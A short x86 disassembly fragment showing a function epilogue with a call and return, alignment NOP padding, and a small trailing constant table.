00002b0e: 89 54 24 0c                mov dword ptr [esp + 0xc], edx
00002b12: 89 44 24 04                mov dword ptr [esp + 4], eax
00002b16: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
00002b1a: 89 04 24                   mov dword ptr [esp], eax
00002b1d: e8 47 d5 ff ff             call 0x69
00002b22: 83 c4 18                   add esp, 0x18
00002b25: 5b                         pop ebx
00002b26: c3                         ret
00002b27: 90                         nop
00002b28: 90                         nop
00002b29: 90                         nop
00002b2a: 90                         nop
00002b2b: 90                         nop
00002b2c: 90                         nop
00002b2d: 90                         nop
00002b2e: 90                         nop
00002b2f: 90                         nop

; --- trailing constant table at 0x2b30 (16 bytes) ---
00002b30: ff ff ff ff 00 00 00 00 ff ff ff ff 00 00 00 00
